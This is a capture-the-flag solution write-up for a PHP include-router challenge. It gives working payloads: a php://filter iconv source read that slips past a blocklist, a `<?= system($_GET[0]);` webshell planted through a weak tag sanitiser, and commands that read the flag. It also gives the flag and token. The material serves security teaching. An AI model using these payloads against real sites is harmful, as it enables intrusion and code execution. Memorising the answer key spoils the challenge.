# Open Book: Veil — solution

```
rectf26{sh0rt_tags_4nd_b4se64_4r3_4ll_y0u_n33d}
```

Three stages. Each one is a different failure, and the stages must be done in
order: the token is in the source, the source is behind the router, and the
flag is behind the code execution.

## 1. Read the application's own source

The router is the 2.1 router with a notes console bolted on:

```php
const OPS_TOKEN = '7c1e9d84b2a5f36e0c8d4b17a9e2f5c3';
const PAGE_BLOCKLIST = '#\.\.|/etc|/proc|/dev|base64|string\.|dechunk|data:|expect://|phar://#i';

$page = $_GET['page'] ?? 'home';
if (!is_string($page) || preg_match(PAGE_BLOCKLIST, $page)) { 400 }

if (($_GET['action'] ?? '') === 'save') { /* token check, then write a note */ }

ob_start();
include $page . '.php';
echo preg_replace('/rectf26\{[^}]*\}/', 'rectf26{redacted}', ob_get_clean());
```

The blocklist bans `..`, `base64`, `string.*` and several wrappers, but not
`php://filter` with `convert.iconv.*`. The document root is
`/var/www/html`, so the router's own file is reachable by absolute path — no
traversal needed — and the appended `.php` lands inside `resource=`:

```
/?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/html/index
```

UTF-16 also means the response filter cannot see anything to redact, and the
source arrives with `OPS_TOKEN` in it.

## 2. Make a note that PHP will execute

The console writes whatever you post to `/var/www/notes/<random>.php` — outside
the document root, so only the router can run it — after a "sanitise" step:

```php
$body = str_ireplace(['<?php', '<?PHP', '?>', '<script'], '', $body);
```

It removes the open *and* close tags of long-form PHP, which looks thorough and
is useless: `<?=` is the short **echo** tag and has been available on every PHP
since 5.4 regardless of `short_open_tag`, and a file does not need a closing tag
at all.

```
POST /?action=save
token=7c1e9d84b2a5f36e0c8d4b17a9e2f5c3
body=<?= system($_GET[0]);
-> {"note":"d0d1cee9d863f7a5"}
```

## 3. Read the flag and get it past the filter

`/var/www/private/flag` has no extension, and the router appends `.php`, so no
amount of wrapper work reaches it: `/var/www/private/flag.php` does not exist.
The note we just wrote runs as the web user, which can read it.

```
/?page=/var/www/notes/d0d1cee9d863f7a5&0=cat /var/www/private/flag
-> rectf26{redacted}
```

Same filter as before: the command's output is inside the include's output
buffer, so the plain read is rewritten on the way out. Encode in the shell
instead:

```
/?page=/var/www/notes/d0d1cee9d863f7a5&0=base64 /var/www/private/flag
-> cmVjdGYyNntzaDBydF90YWdzXzRuZF9iNHNlNjRfNHIzXzRsbF95MHVfbjMzZH0K
```

Decode and you are done. (`base64` is blocked as a *page name*; it is just a
command argument here.)

## 4. Reproducing

```bash
docker compose up -d --build
python3 solution/solve.py --url http://127.0.0.1:8082
# [+] ops token: 7c1e9d84b2a5f36e0c8d4b17a9e2f5c3
# [+] note written: /var/www/notes/d0d1cee9d863f7a5.php
# rectf26{sh0rt_tags_4nd_b4se64_4r3_4ll_y0u_n33d}
```

`solution/run.sh` is up → solve → teardown, which is what the house verifier
runs.

## References

* PHP manual, short echo tag `<?=` (always available since 5.4, unaffected by
  `short_open_tag`): <https://www.php.net/manual/en/language.basic-syntax.phptags.php>
* PHP manual, `str_ireplace` — the sanitiser here, and why character-level
  replacement of tags is not a sanitiser:
  <https://www.php.net/manual/en/function.str-ireplace.php>
* PHP manual, `php://filter` / `convert.iconv.*`, used for both the source read
  and (in the previous challenge) the filter bypass:
  <https://www.php.net/manual/en/wrappers.php.php>
* Synacktiv, *PHP filter chains: file read from error-based oracle* — the full
  power of `convert.iconv` chains:
  <https://www.synacktiv.com/en/publications/php-filter-chains-file-read-from-error-based-oracle.html>
* CVE-2021-3129 (Laravel Ignition) — attacker-controlled content landing in a
  file that is later included, which is the shape of stage 2 and 3 here:
  <https://nvd.nist.gov/vuln/detail/CVE-2021-3129>
* CVE-2018-12613 (phpMyAdmin) — an include router plus a filter that did not
  match what PHP actually parsed:
  <https://nvd.nist.gov/vuln/detail/CVE-2018-12613>
* PayloadsAllTheThings, file inclusion (notes console / log poisoning family):
  <https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion>
